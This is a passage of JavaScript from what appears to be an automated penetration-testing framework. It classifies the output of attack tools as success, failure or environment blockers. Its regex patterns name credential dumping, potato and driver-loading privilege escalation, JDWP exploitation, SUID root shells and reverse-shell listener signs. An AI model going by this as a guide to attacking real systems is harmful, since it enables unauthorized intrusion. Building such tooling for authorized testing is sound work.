    var auth = nonAmbientProof.some(function (f) { return /^(?:(?:smb|ldap|winrm|rdp|ssh|mssql|ftp|wmi|web)\.authenticated|db\.session|credential\.validated|ad\.anonymous_bind|smb\.(?:null_session|guest_session))$/.test(f.kind); });
    var isMultiNxcSweep = /\b(?:nxc|netexec|crackmapexec|cme)\b/i.test(command)
      && (command.indexOf(';') >= 0
        || /&&|\|\||\r?\n/.test(command)
        || (command.match(/\b(?:nxc|netexec|crackmapexec|cme)\s+\w+/gi) || []).length >= 2
        || (command.match(/(?<![\d.\/A-Za-z])(?:\d{1,3}\.){3}\d{1,3}(?![\d.\/])/g) || []).length >= 2
        || obs.some(function (o) { return o.target && obs[0] && o.target !== obs[0].target; })
        || obs.some(function (o) { return o.service && obs[0] && o.service !== obs[0].service; }));
    var mixedAuth = !isMultiNxcSweep && !hasPositiveCredPanelSuccess && obs.some(function (o) { return o.authentication === 'accepted'; }) && obs.some(function (o) { return o.authentication === 'rejected'; });
    var isNxcExplicitOpFail = /\[-\]\s*Error executing (?:powershell )?command|\bis not recognized as (?:an internal or external command|the name of a cmdlet)/i.test(text);
    var operation = (/\b(?:nxc|netexec|crackmapexec|cme)\b/i.test(command) && /(?:\s--(?:users|groups|local-groups|shares|rid-brute|pass-pol|loggedon-users|sessions|disks|computers|ntds|sam|lsa|dpapi|mkfile|put-file|get-file|spider|gmsa|laps|kerberoasting|asreproast|bloodhound)\b|\s-(?:M|[xX])\s)/i.test(command))
      || isNxcExplicitOpFail;
    var positiveAuthNonOp = auth && !operation;
    var isBenignTriageEarly = retireActEarly === 'custom-script-triage' || retireActEarly === 'windows-custom-script-triage' || retireActEarly === 'linux-root-script-inspect' || retireActEarly === 'windows-custom-binary-triage' || retireActEarly === 'linux-custom-binary-triage';
    var isFlagHuntCmd = retireActEarly === 'flag-hunt-linux' || retireActEarly === 'flag-hunt-windows'
      || retireActEarly === 'flag-hunt-root-linux' || retireActEarly === 'flag-hunt-root-windows'
      || (/(?:^|[\s;|&])(?:cat|type|head|tail|more|less|find|dir|Get-Content|Get-ChildItem|gci|gc)\b[^\r\n]*(?:local|user|proof|root)\.txt/i.test(command) && !/\b(?:linpeas|winpeas|linux-enum|windows-enum)\b/i.test(command));
    var isRootFlagCmd = (retireActEarly === 'flag-hunt-root-linux' || retireActEarly === 'flag-hunt-root-windows')
      || (/(?:proof|root)\.txt/i.test(command) && !/(?:local|user)\.txt/i.test(command));
    var flagCapturedForCmd = facts.some(function (f) {
      if (!supported(f)) return false;
      return isRootFlagCmd ? (f.kind === 'objective.root_flag') : (f.kind === 'objective.local_flag' || f.kind === 'objective.flag');
    });
    var isDeniedFlagRead = !!(denial && isFlagHuntCmd && !flagCapturedForCmd);
    var resultProof = nonAmbientProof.some(function (f) {
      if (operation && /^smb\.(?:null_session|guest_session)$/.test(f.kind)) return false;
      if (isBenignTriageEarly && f.kind === 'loot.files') return false;
      if (isDeniedFlagRead && /^(?:objective\.flag_located|scan\.local\.|foothold\.|access\.|host\.|loot\.files$)/.test(f.kind || '')) return false;
      if ((rejected || hasTerminalAuthFailure || denial) && /^(?:vuln|exploit)\./.test(f.kind)) return false;
      if ((hasEarlyHardEnv || rejected || hasTerminalAuthFailure || denial) && /^(?:web\.login_form|web\.parameterized)$/.test(f.kind || '') && !/^\s*(?:<\s*)?HTTP\/[12](?:\.\d)?\s+\d{3}\b|<(?:html|form|input)\b/im.test(text)) return false;
      return !/^(?:blocker\.|scan\.nmap\.|host\.|port:|ports\.|service\.|(?:smb|ldap|kerberos|winrm|rdp|ssh|mssql|ftp|wmi|postgres|redis|rsync)\.(?:reachable|authenticated)$|(?:ftp|ssh|smtp|http|https|snmp|dns|vnc|mysql|mssql)\.banner$|exploit\.versioned_banner$|db\.(?:session|reachable)$|smb\.(?:signing|smbv1)$|ldap\.(?:signing_not_required|channel_binding_disabled|signing)$|ad\.(?:domain_known|base_dn|dc_candidate|anonymous_bind)$|credential\.(?:available|validated|plaintext|hash|candidate|ntlm_hash)$)/.test(f.kind);
    });
    var substantiveProof = resultProof || nonAmbientProof.some(function (f) {
      if (f.kind === 'credential.available' && (operation || done.negative) && f.value && /^(?:nxc|pth|kerberos-ccache)$/.test(String(f.value.method || ''))) return false;
      if (isBenignTriageEarly && f.kind === 'loot.files') return false;
      if (isDeniedFlagRead && /^(?:objective\.flag_located|scan\.local\.|foothold\.|access\.|host\.|loot\.files$)/.test(f.kind || '')) return false;
      if ((rejected || hasTerminalAuthFailure || denial) && /^(?:vuln|exploit)\./.test(f.kind)) return false;
      return /^(?:hash\.|credential\.(?:available|plaintext|candidate|ntlm_hash|ssh_key|certificate)|privesc\.|loot\.|vuln\.|exploit\.|db\.(?:tables|databases|hashes|creds))/.test(f.kind || '')
        || (!operation && /^smb\.(?:null_session|guest_session)$/.test(f.kind || ''));
    });
    if (bareTruncated && (substantiveProof || done.complete)) {
      truncated = false;
    }
    if (httpAppLoginFailure) {
      var hasNewWebSurface = resultProof || nonAmbientProof.some(function (f) {
        if (f.kind === 'web.login_form' || f.kind === 'web.parameterized') return false;
        if (f.kind === 'http.reachable') {
          var via = f.value && String(f.value.via || '');
          if (via === 'http-auth-surface') return false;
          return !priorKinds['http.reachable'];
        }
        return /^(?:web\.|http\.(?:headers|response)$)/.test(f.kind || '');
      });
      done = { complete: true, negative: !hasNewWebSurface };
    } else if (/PRIVILEGES INFORMATION/i.test(text) && /Privilege Name|={5,}/i.test(text) && !nonAmbientProof.some(function (f) { return f.kind === 'privesc.windows_privilege'; })) {
      done = { complete: true, negative: true };
    }
    var isPotatoCallbackSpawnLine = /\[\+\]\s*CreateProcess\w*(?:\(\))?\s*OK\b/i.test(text)
      || (/\[\*\]\s*Find\s+System\s+Token\s*:\s*True\b/i.test(text) && /\[\*\]\s*process\s+start\s+with\s+pid\s+\d+\b/i.test(text))
      || /\[\+\]\s*Process\s+(?:created|spawned)[^\r\n]*\bpid\s*\d*\b/i.test(text);
    var pcOut = OBOL._parserCommon || {};
    var hasStandaloneAdminFailOut = pcOut._has_obol_local_admin_failed ? pcOut._has_obol_local_admin_failed(text) : /^[ \t]*OBOL_LOCAL_ADMIN_FAILED[ \t]*$/im.test(text);
    var hasPotatoDetachedOk = !hasPositiveAccess && !hasEarlyHardEnv && !denial && !rejected && !truncated && !hasStandaloneAdminFailOut
      && !nonAmbientProof.some(function (f) { return f && (f.kind === 'access.system' || f.kind === 'access.admin'); })
      && isPotatoCallbackSpawnLine
      && !/\[-\][^\r\n]*\b(?:failed|error)\b|\b(?:Operation failed|CreateProcess\w*(?:\(\))?\s*failed|Cannot create process)\b|\^C|\bCtrl[-+]C\b/i.test(text);
    var isPotatoCmdOrBanner = /\b(?:PrintSpoofer(?:64|32)?|GodPotato(?:-[A-Za-z0-9_]+)?|JuicyPotato(?:NG)?|SigmaPotato|RoguePotato|SweetPotato|EfsPotato)\b/i.test(command)
      || /\[\+\]\s*Found privilege:\s*Se(?:Impersonate|AssignPrimaryToken)Privilege\b|\[\+\]\s*Named pipe listening\b|\[\*\]\s*Start Search System Token\b/i.test(text);
    var psWrappedErr = pcOut._extract_ps_native_err_payloads ? pcOut._extract_ps_native_err_payloads(text) : '';
    var hasPsNativeErr = pcOut._has_ps_native_cmd_error ? pcOut._has_ps_native_cmd_error(text) : /FullyQualifiedErrorId\s*:\s*NativeCommandError|\bRemoteException\b/i.test(text);
    var potatoMissingExe = /(?:PrintSpoofer(?:64|32)?|GodPotato(?:-[A-Za-z0-9_]+)?|JuicyPotato(?:NG)?|SigmaPotato|RoguePotato|SweetPotato|EfsPotato|nc(?:64)?)(?:\.exe)?['"]?\s+is not recognized\b/i.test(text)
      || (/\bis not recognized as (?:an internal or external command|the name of a cmdlet)/i.test(text) && !/['"]-(?:eq|ne|gt|lt|ge|le|match|notmatch|like)['"]\s+is not recognized\b/i.test(text));
    var hasPotatoHardBlocker = facts.some(function (f) {
      return supported(f) && /^blocker\.(?:missing_arsenal_file|missing_tool|cmd_powershell_syntax|powershell_and_separator|missing_local_file|amsi|av_blocked|clm|callback_refused|prompt_length_limit|winrm_upload)$/.test(f.kind || '')
        && !(f.kind === 'blocker.missing_tool' && hasPsNativeErr && !potatoMissingExe);
    }) || potatoMissingExe || /The system cannot find the (?:path|file) specified\.|command not found|This script contains malicious content and has been blocked/i.test(text);
    var potatoFailPat = /\[\+\]\s*Found privilege:\s*Se(?:Impersonate|AssignPrimaryToken)Privilege\b|\[\+\]\s*Named pipe listening\b|\[\*\]\s*Start Search System Token\b|Operation failed or timed out|CoGetInstanceFromIStorage|RpcServerRegisterIf[^\r\n]*failed|(?:CreateNamedPipe|ImpersonateNamedPipeClient|ConnectNamedPipe|WaitForSingleObject|OpenThreadToken|RpcOpenPrinter|CreateProcess\w*)\s*\([^)]*\)\s*failed|\[-\]\s*Cannot create (?:process|named pipe)|Named pipe wait timed out|\^C|\bCtrl[-+]C\b/i;
    var hasPotatoRuntimeFailSig = facts.some(function (f) { return supported(f) && f.kind === 'blocker.potato'; })
      || hasStandaloneAdminFailOut
      || potatoFailPat.test(text)
      || !!(psWrappedErr && (potatoFailPat.test(psWrappedErr) || (pcOut._has_obol_local_admin_failed ? pcOut._has_obol_local_admin_failed(psWrappedErr) : /^[ \t]*OBOL_LOCAL_ADMIN_FAILED[ \t]*$/im.test(psWrappedErr))))
      || (hasPsNativeErr && !/\bAccess to the path\b[^\r\n]*\bis denied/i.test(text));
    var isPotatoDryAttempt = !hasPositiveAccess && !hasPotatoHardBlocker && !hasPotatoDetachedOk && !truncated
      && !nonAmbientProof.some(function (f) { return f && (f.kind === 'access.system' || f.kind === 'access.admin'); })
      && isPotatoCmdOrBanner
      && hasPotatoRuntimeFailSig;
    if (isPotatoDryAttempt) {
      done = { complete: true, negative: true };
    }
    var isDriverLoadDryAttempt = !hasPositiveAccess && !denial && !truncated
      && !nonAmbientProof.some(function (f) { return f && (f.kind === 'access.system' || f.kind === 'access.admin'); })
      && (/\b(?:EoPLoadDriver|ExploitCapcom|Capcom\.sys|NtLoadDriver)\b/i.test(command) || /\[\+\]\s*Loading Driver:|\[\*\]\s*Capcom\.sys exploit\b|\bNTSTATUS:\s*(?:0x)?[0-9a-f]{8}\b|\bNtLoadDriver=0x[0-9a-f]+\b/i.test(text))
      && (/\bNTSTATUS:\s*(?:0x)?[8c][0-9a-f]{7}\b|\bNtLoadDriver=0x[8c][0-9a-f]{7}\b|\[-\]\s*(?:CreateFile|DeviceIoControl|Token stealing|SeLoadDriverPrivilege)\s+failed\b|\[-\]\s*Error while creating registry keys\b/i.test(text));
    if (isDriverLoadDryAttempt) {
      done = { complete: true, negative: true };
    }
    var mssqlExecLines = text.split(/\r?\n/).map(function (l) { return l.trim(); }).filter(function (l) {
      return l && !_PROMPT_ONLY_LINE_RE.test(l) && !/^\s*[$#]\s+\S/.test(l);
    });
    var isMssqlNoSysadminExecNoop = /\b(?:nxc|netexec|crackmapexec|cme)\s+mssql\b[^\r\n]*\s-(?:x|X)\s/i.test(command)
      && /\bMSSQL\b[^\r\n]*\[\+\]/i.test(text)
      && !/\(Pwn3d!\)/i.test(text)
      && !hasHardTransportReject
      && !denial
      && mssqlExecLines.length > 0
      && mssqlExecLines.every(function (l) { return /^\s*MSSQL\s+\S+\s+\d+\s+\S+\s+\[\s*[*+]\s*\]/i.test(l); });
    var isMssqlPrivNoEscalation = /\b(?:nxc|netexec|crackmapexec|cme)\s+mssql\b[^\r\n]*\s-(?:M|-module)\s+mssql_priv\b/i.test(command)
      && /\bMSSQL\b[^\r\n]*\[\+\]/i.test(text)
      && !/\(Pwn3d!\)/i.test(text)
      && !nonAmbientProof.some(function (f) { return f && f.kind === 'mssql.sysadmin'; })
      && !hasHardTransportReject
      && mssqlExecLines.length > 0
      && mssqlExecLines.every(function (l) { return /^\s*MSSQL(?:_PRIV)?\s+\S+\s+\d+\s+\S+\s+\[\s*[*+-]\s*\]/i.test(l); });
    var isMssqlNoLinkedServers = (/\b(?:nxc|netexec|crackmapexec|cme)\s+mssql\b[^\r\n]*(?:\bsys\.servers\b|\bis_linked\b|-(?:M|-module)\s+enum_links\b)/i.test(command) || (/\bMSSQL\b[^\r\n]*\[\+\]/i.test(text) && /\bis_linked\b/i.test(text)))
      && /\bMSSQL\b[^\r\n]*\[\+\]/i.test(text)
      && !hasHardTransportReject
      && !denial
      && !nonAmbientProof.some(function (f) { return f && (f.kind === 'mssql.linked_servers' || f.kind === 'db.linked_server' || f.kind === 'foothold.windows'); });
    if (isMssqlNoSysadminExecNoop || isMssqlPrivNoEscalation || isMssqlNoLinkedServers) {
      done = { complete: true, negative: true };
    }
    var isMissingTargetCompiler = /\[-\]\s*Exploit failed:\s*no C compiler\s*\(gcc\/cc\)\s*on target/i.test(text)
      && !hasPositiveAccess
      && !nonAmbientProof.some(function (f) { return f && /^(?:access\.(?:root|admin|system)|foothold\.root)$/.test(f.kind || ''); });
    var hasGcoreSaved = /\bSaved corefile\s+\S+/i.test(text);
    var envText = (resultProof || hasGcoreSaved)
      ? text.replace(/^\s*(?:cat|ls|find|grep|egrep|fgrep|rg|stat|head|tail|file):\s+[^\r\n]*No such file or directory\s*$/gim, '')
      : text;
    envText = envText.replace(/^[^\r\n]*\.{1,2}\/sysdeps\/[^\r\n]*:\s*No such file or directory\.?\s*$/gim, '');
    envText = envText.replace(/^\s*npm\s+WARN\b[^\r\n]*$/gim, '');
    envText = envText.replace(/^\s*debug\d+:\s+[^\r\n]*No such file or directory\s*$/gim, '');
    if (/\s--spider\b|-m\s+spider_plus\b/i.test(command) || /\[\*\]\s*Spidering\b/i.test(text)) {
      envText = envText.replace(/NT_STATUS_BAD_NETWORK_NAME|NT_STATUS_OBJECT_PATH_NOT_FOUND/gi, '');
    }
    if (/\bgit-dumper\b/i.test(command) && /(?:\[-\]\s*Running git checkout\b|^commit\s+[0-9a-f]{40}\b)/im.test(text)) {
      envText = envText.replace(/Traceback \(most recent call last\):?/gi, '');
    }
    if (/\b(?:bloodyAD\.exceptions\.NoResultError|LDAPBindException|badldap\.\S*LDAP\w*Exception|LDAP(?:Modify|Add|Delete|InsufficientAccessRights)Exception|invalidCredentials|SEC_E_LOGON_DENIED|insufficientAccessRights|ERROR_DS_INSUFF_ACCESS_RIGHTS|INSUFF_ACCESS_RIGHTS)\b/i.test(text)) {
      envText = envText.replace(/Traceback \(most recent call last\):?/gi, '');
    }
    if (hasGcoreSaved) {
      envText = envText.replace(/^[^\r\n]*\.(?:c|cc|cpp|h|S):\s*No such file or directory\.?\s*$/gim, '');
    }
    if (/\bps\s+(?:aux|-ef|ef)\b/i.test(command) || /^[ \t]*(?:USER|UID)[ \t]+PID[ \t]+(?:%CPU|PPID)\b/im.test(envText)) {
      envText = envText.replace(/^[ \t]*[A-Za-z_][A-Za-z0-9_.$-]{0,31}[ \t]+\d{1,7}[ \t]+(?:\d+\.\d+[ \t]+\d+\.\d+[ \t]+\d+[ \t]+\d+|\d+[ \t]+\d+[ \t]+\S+)[ \t]+\S+[ \t]+\S+[ \t]+[^\r\n]+$/gm, '');
    }
    var hasSuidRootbashProof = /^-[rwx-]{2}[sS][rwxstST-]{6}[.+@]?\s+\d+\s+root\s+\S+[^\r\n]*\/\.?rootbash\s*$/im.test(text)
      && !/ls:\s+cannot access[^\r\n]*rootbash[^\r\n]*No such file or directory/i.test(text);
    var hasPositiveRootProof = hasSuidRootbashProof
      || nonAmbientProof.some(function (f) { return f && /^(?:access\.(?:root|admin|system)|foothold\.root)$/.test(f.kind || ''); })
      || /\b(?:e?uid)=0\(root\)|rootbash[^#\r\n]*#/i.test(text);
    var hasJdbSuspendFailure = !hasPositiveRootProof
      && (/(?:Unable to set breakpoint\b|Unable to attach to target VM\b|\bNo frames on the current call stack\b|com\.sun\.jdi\.NativeMethodException\b|Cannot set breakpoints on native methods|com\.sun\.tools\.example\.debug\.expr\.(?:ParseException|TokenMgrError)\b|\bIncompatibleThreadStateException\b|\bCurrent thread isn't suspended\.?|Name unknown:\s*java\.lang\.Runtime|ls:\s+cannot access[^\r\n]*\/\.?rootbash[^\r\n]*No such file or directory)/i.test(text)
        || (/\bNothing suspended\./i.test(text) && !/\bBreakpoint hit:/i.test(text)));
    var hasLineAnchoredJdwpError = !hasPositiveRootProof
      && /^[ \t]*\[-\]\s*(?:Exploit failed:\s*JDWP\b|Failed to trigger JDWP\b)/im.test(text);
    var hasJdwpOrJdbFailure = hasJdbSuspendFailure || hasLineAnchoredJdwpError;
    var isJohnHashcatNoHashesNeg = /\b(?:hashcat|john)\b/i.test(command) && /\bNo password hashes loaded\b/i.test(text) && !/Token length exception|Separator unmatched|Signature unmatched|Line-length exception/i.test(text);
    var isLocalTriageMissingBin = /(?:^|\n)[^\r\n]{0,160}\b(?:strings|ilspycmd|monodis|file|objdump|readelf|nm|ldd):[^\r\n]*:\s*No such file(?:\s+or\s+directory)?\b|\bFileNotFoundException\b[^\r\n]*\/tmp\/triage\/|\bCannot open assembly\b[^\r\n]*No such file|\bmv:\s+cannot stat\b[^\r\n]*\/tmp\/[^\r\n]*:\s*No such file/i.test(text);
    var hardEnvironment = isLocalTriageMissingBin || hasPanelTokenFail || (/Could not resolve host/i.test(text))
      || ((retireActEarly === 'vestacp-auth-rce' || retireActEarly === 'validate-web-panel') && !hasPositiveAccess && /^\s*(?:<\s*)?HTTP\/[12](?:\.\d)?\s+50\d\b/im.test(text))
      || (!guestDisabled && /(?:^|\n)(?:[^\n]{0,150})?(?:command not found|is not recognized as (?:an internal or external command|the name of a cmdlet)|\[-\]\s*Error executing (?:powershell )?command,\s*non-zero return code|UNEXPECTED_EOF_WHILE_READING|socket ssl wrapping error|TLS connect error|SSL_connect returned=|dns\.resolver\.(?:LifetimeTimeout|NoNameservers)|The DNS operation timed out|;;\s*communications error to \S+:\s*(?:timed out|end of file)|;;\s*no servers could be reached|\[-\]\s*list index out of range\b|\bException:\s*Connection closed!|ldap_result:\s*Can't contact LDAP server|\b421\s+Service not available,\s*remote server has closed connection|\b500\s+Illegal\s+PORT\s+command\b|\bPORT\s+command\s+failed\b|\buse\s+--passive-ftp\b|\bconsider\s+using\s+PASV\b|\bcurl:\s*\(\d+\)|\bEmpty reply from server\b|\bERROR Opening:\s*\S+\s*-\s*end of file reached\b|\bserver closed the connection unexpectedly\b|\bError:\s*Server closed the connection\b|\[-\]\s*Failed to enumerate host info for \S+,\s*error:\s*\[Errno \d+\]|\bUnknown SSH Version,\s*skipping\b|(?:kex|ssh)_exchange_identification:\s*(?:Connection closed by remote host|read:\s*Connection reset by peer)|The system cannot find the (?:path|file) specified\.|Cannot find path '[^'\r\n]+' because it does not exist\.|No such file or directory|unrecognized (?:option|arguments?)|invalid option|missing (?:required )?(?:option|argument)|SyntaxError:|ModuleNotFoundError:|ImportError:|externally-managed-environment|version ['`"]?GLIBC_2\.\d+|cannot execute binary file:\s*Exec format error|Traceback \(most recent call last\):?|\b(?:SSHException|ConnectionResetError)\b|Connection (?:refused|reset)|could not connect|unable to (?:connect|access cluster)\b|\bFailed to connect\b|error on running gobuster|No route to host|NT_STATUS_(?:HOST_UNREACHABLE|NETWORK_UNREACHABLE|IO_TIMEOUT|CONNECTION_REFUSED|BAD_NETWORK_NAME)|timeout occurred during the request|Detected 0 hosts serving SMB|Broken pipe|Name or service not known|Temporary failure in name resolution|Network is unreachable|\b(?:connection|request|operation|scan|socket|read)\s+timed?\s*out\b|(?<!nmblookup[^\n]{0,40})\btimed\s+out\b|KRB_AP_ERR_SKEW|clock skew too great|STATUS_PASSWORD_(?:MUST_CHANGE|EXPIRED)|STATUS_ACCOUNT_(?:LOCKED_OUT|DISABLED|RESTRICTION|EXPIRED)|\bThis account is currently not available\.?|\bprotocol negotiation failed:\s*NT_STATUS_[A-Z0-9_]+\b|\[-\]\s*Failed to load extension:|\bMeterpreter session \d+ closed\.\s*Reason:\s*Died\b|BIO_do_handshake failed|freerdp_tls_handshake|ERRCONNECT_TLS_CONNECT_FAILED|Set-WSManQuickConfig\s*:\s*Access is denied|WsManError,Microsoft\.WSMan\.Management|WinRM::WinRMHTTPTransportError|WinRM::FS::Core::FileTransporter|Bad HTTP response returned from server|Could not decrypt NTLM message|\bError:\s*upload failed\b|Warning:\s*Cleaning up and exiting|unsupported hash type MD4|End-of-central-directory signature not found|This script contains malicious content and has been blocked|\bAMSI_RESULT_DETECTED\b)/i.test(envText))
      || (!guestDisabled && hasJdwpOrJdbFailure)
      || (!guestDisabled && !denial && !hasHardTransportReject && /(?:^|\n)\s*\(error\)\s+ERR\b/i.test(text))
      || (!guestDisabled && /(?:^|\n)\s*(?:-?(?:\/(?:usr\/(?:local\/)?)?bin\/)?(?:ba|da|a|z|k|c|tc)?sh:\s*(?:line\s+\d+:\s*|\d+:\s*)?[A-Za-z0-9_./-]+:\s*not found\b|Command\s+['"`][^'"`\r\n]+['"`]\s+not found\b)/i.test(text))
      || (opts.context && opts.context.locus === 'onhost' && !/(?:OBOL_STAGE_B64|--directory\s+\/tmp\/obol-|\bpython3?\s+-m\s+http\.server\b)/i.test(command) && /\buid=\d+\(kali\)|\bS-kali\b/i.test(text))
      || (!guestDisabled && /(?:^|\n)\s*-?(?:\/(?:usr\/(?:local\/)?)?bin\/)?(?:ba|da|a|z|k|c|tc)?sh:\s*(?:event not found:|![^\r\n:]*:\s*event not found\b|bad pattern:|parse error near\b|syntax error near unexpected token\b)/i.test(text))
      || (!guestDisabled && /(?:^|\n)\s*Error:\s*invalid line \d+ in \/\S+:/i.test(text))
      || (!guestDisabled && !isHttpResp && /\b(?:SSLCertVerificationError|CERTIFICATE_VERIFY_FAILED|ProxyError)\b/.test(text))
      || isPivotBlackhole
      || isPromptLengthLimit
      || isAgentConnectMissing
      || facts.some(function (f) {
        if (!supported(f)) return false;
        if (f.kind === 'blocker.hash_format' && isJohnHashcatNoHashesNeg) return false;
        return /^blocker\.(?:amsi|av_blocked|clm|proxychains_ad_timeout|passive_osint_private_ip|ligolo_perm_recovery|ligolo_keepalive_drop|ligolo_no_session|pivot_route_blackhole|pivot_tunnel_down|callback_refused|missing_option|prompt_length_limit|clock_skew|name_resolution|no_tty|crlf|hash_format|hashcat_env|web_wildcard|tls_scheme|kerberos_spn|xp_cmdshell_disabled|password_change|ntlm_disabled|ldap_signing|nxc_c_share_denied|nxc_spider_usage|account_restricted|winrm_closed|winrm_upload|py2_syntax_or_module|exploit_script_bug|python_dep_or_pep668|hardcoded_proxy|tls_cert_verify|glibc_or_arch_mismatch|service_unavailable|powershell_and_separator|cmd_powershell_syntax|staging_listener_down|missing_arsenal_file|missing_tool|shell_history_expansion)$/.test(f.kind || '');
      });
    var textForUsage = text.replace(/^\s*(?:#+|\/\/+|\/\*+|\*(?!\]))[^\r\n]*?\busage:[^\r\n]*$/gim, '');
    var hasExecProgressOrSocketOpen = /^\s*\[\+\]\s+(?:Payload|Exploit|Connected|Connection|Sending|Sent|Shell|Target|Success|Authenticated|Logged\s+in|Bind|Trigger)\b/im.test(text)
      || /^\(UNKNOWN\)\s+\[\d{1,3}(?:\.\d{1,3}){3}\]\s+\d{1,5}\s+\([^)]*\)\s+open\b/im.test(text)
      || /\bConnection to \S+ \d+ port \[[^\]]+\] succeeded!/i.test(text)
      || /\bconnect to \[\d{1,3}(?:\.\d{1,3}){3}\]\s+from\b|\bConnection received on\s+\S+\s+\d+\b/i.test(text)
      || /\b(?:Command shell|Meterpreter)\s+session\s+\d+\s+opened\b/i.test(text);
    var explicitHelpCmd = /(?:^|\s)(?:--help|-help|\/\?)(?:\s|$)|(?:^|\s)-h\s*$/i.test(command.trim());
    var helpUsagePrinted = explicitHelpCmd && !hardEnvironment && !denial && !rejected && /(?:^|\n)(?:[^\n]{0,150})?\b(?:usage|options|synopsis):/i.test(text);
    if (helpUsagePrinted && !done.complete) {
      done = { complete: true, negative: false };
    }
    var usageSignal = !guestDisabled && !isPassiveLocalFileView && !explicitHelpCmd && !hasExecProgressOrSocketOpen && /(?:^|\n)(?:[^\n]{0,150})?\busage:/i.test(textForUsage);
    var isCompletedNmapScan = !isPivotBlackhole && (/\bnmap\b|\bmasscan\b/i.test(command) || /<nmaprun\b|Nmap scan report for/i.test(text)) && done.complete && !done.negative;
    var hasFullPeasEnumFact = facts.some(function (f) { return supported(f) && f.kind === 'host.local_enum'; });
    var hasAnyRealBlockerFact = facts.some(function (f) { return supported(f) && /^blocker\./.test(f.kind || ''); });
    var isCompletedPeasScan = hasFullPeasEnumFact && done.complete && !truncated && !hasAnyRealBlockerFact;
    var isUserminKeyTriggerTimeout = !hasPositiveAccess
      && (retireActEarly === 'usermin-auth-rce' || /\b50234\.py\b|\/gnupg\/edit_key\.cgi/i.test(command + '\n' + text))
      && /^\s*\[\+\]\s*Login\s+successfully\b/im.test(text)
      && (/^\s*\[\+\]\s*(?:Key\s*:\s*idx=|Payload\s+dispatched\s+to\s+edit_key\.cgi)/im.test(text) || /\/gnupg\/edit_key\.cgi/i.test(text))
      && !/^\s*\[\-\]\s*(?:GnuPG key list empty on list_keys\.cgi|No edit_key entries returned from list_keys)\b/im.test(text)
      && (/\b(?:ReadTimeoutError|Read timed out)\b/i.test(text) || /^\s*\[\+\]\s*Payload\s+dispatched\s+to\s+edit_key\.cgi/im.test(text));
    if (isCompletedNmapScan || isCompletedPeasScan) {
      denial = false;
      rejected = false;
      hardEnvironment = false;
      usageSignal = false;
    }
    if (isUserminKeyTriggerTimeout) {
      denial = false;
      rejected = false;
      hardEnvironment = false;
      usageSignal = false;
    }
    var environment = hardEnvironment || (usageSignal && !substantiveProof);
    var hasPositiveAuthOrLoot = nonAmbientProof.some(function (f) {
      return /^(?:[a-z0-9_]+\.authenticated$|db\.session$|credential\.(?:validated|available|plaintext|ntlm_hash|ssh_key|certificate)$|hash\.|loot\.|foothold\.|access\.|privesc\.|ad\.(?:acl_lead|attack_paths|control_paths|domain_control|user_list)|smb\.(?:shares|readable_share|writable_share)|web\.(?:cmdi|sqli|lfi|ssrf|ssti|xxe|upload|nosqli)_confirmed$)/.test(f.kind || '');
    }) || obs.some(function (o) { return o.authentication === 'accepted'; });
    var suidChmodLines = text.split(/\r?\n/).map(function (l) { return l.trim(); }).filter(Boolean);
    var silentSuidChmodStage = /\bchmod\s+(?:-[a-zA-Z]+\s+)*(?:[ugoa]*\+s|[0-7]?[46]7[57][57])\b/i.test(command)
      && !denial && !rejected && !truncated && !hasPositiveAccess
      && !/(?:chmod:\s+[^\r\n]*(?:Operation not permitted|Permission denied|No such file or directory)|command not found)/i.test(text)
      && (!suidChmodLines.length
        || suidChmodLines.every(function (l) { return _PROMPT_ONLY_LINE_RE.test(l); })
        || (/\bProxyCommand=/i.test(command) && /kex_exchange_identification|ssh_exchange_identification|Connection closed by UNKNOWN/i.test(text)));
    var isMobileMouseKeystrokeDispatch = !hasPositiveAccess
      && (retireActEarly === 'mobile-mouse-rce' || /\b51010(?:_p)?\.py\b|\b9099\b/i.test(command + '\n' + text))
      && /Executing The Command Shell\.\.\.|Take The Rose/i.test(text);
    var isMobileMousePortRefused = !hasPositiveAccess
      && (retireActEarly === 'mobile-mouse-rce' || /\b51010(?:_p)?\.py\b|\b(?:9099|1978)\b/i.test(command + '\n' + text))
      && /ConnectionRefusedError:\s*\[Errno\s*111\]\s*Connection refused/i.test(text);
    var textWinSvcErr = text.split(/\r?\n/).filter(function (ln) {
      return !/^(?:\*?Evil-WinRM\*?\s+)?(?:PS\s+)?(?:[A-Za-z]:\\[^>]*>)?\s*powershell(?:\.exe)?\b[^\r\n]*(?:Move-Item|Copy-Item|Set-Content|\$sr=|sc\.exe\s+stop)/i.test(ln.trim());
    }).join('\n');
    var isWinSvcOpCtx = !hasPositiveAccess
      && (retireActEarly === 'weak-service-permissions' || /\bsc(?:\.exe)?\s+(?:stop|start|query)\b|Restart failed or locked/i.test(command + '\n' + text));
    var hasWinSvc1056 = isWinSvcOpCtx && (/\[SC\]\s*StartService\s+FAILED\s+1056\b|An instance of the service is already running/i.test(textWinSvcErr));
    var hasWinSvc1062Stopped = isWinSvcOpCtx && (/\[SC\]\s*ControlService\s+FAILED\s+1062\b|The service has not been started\.|STATE\s*:\s*1\s+STOPPED/i.test(textWinSvcErr));
    var hasWinSvc1053 = isWinSvcOpCtx && (/\[SC\]\s*StartService\s+FAILED\s+1053\b|service did not respond to the start or control request/i.test(textWinSvcErr));
    var hasWinSvcAccessDenied = isWinSvcOpCtx && /(?:OpenService|ControlService|StartService)\s+FAILED\s+5\b|\bAccess is denied\b/i.test(textWinSvcErr);
    var isWinSvcRestartSnag = hasWinSvc1056 || hasWinSvc1062Stopped || hasWinSvc1053 || (isWinSvcOpCtx && /^[^\r\n]*Restart failed or locked/im.test(textWinSvcErr));
    var asyncListenerDispatchStage = !denial && !rejected && !environment && !truncated && !hasPositiveAccess
      && (isUserminKeyTriggerTimeout || isMobileMouseKeystrokeDispatch || (!done.negative && /\b(?:make sure you have a listener|check your listener|waiting for (?:reverse )?(?:shell|callback)|payload sent[^\r\n]*listener|Payload dispatched to edit_key\.cgi)\b/i.test(text)));
    var busyboxWgetSuccess = (/100%\s*\|[*=]+\|/.test(text) || _isGnuWgetSuccess(text))
      && !/\bwget:\s*(?:server returned error|can't connect|bad address|download timed out|unable to resolve)/i.test(text)
      && !denial && !rejected && !environment && !truncated;
    var npmInstallSuccess = _isNpmInstallSuccess(command, text)
      && !denial && !rejected && !environment && !truncated;
    var curlJsonSuccess = _isValidCurlJsonSuccess(command, text)
      && !denial && !rejected && !environment && !truncated;
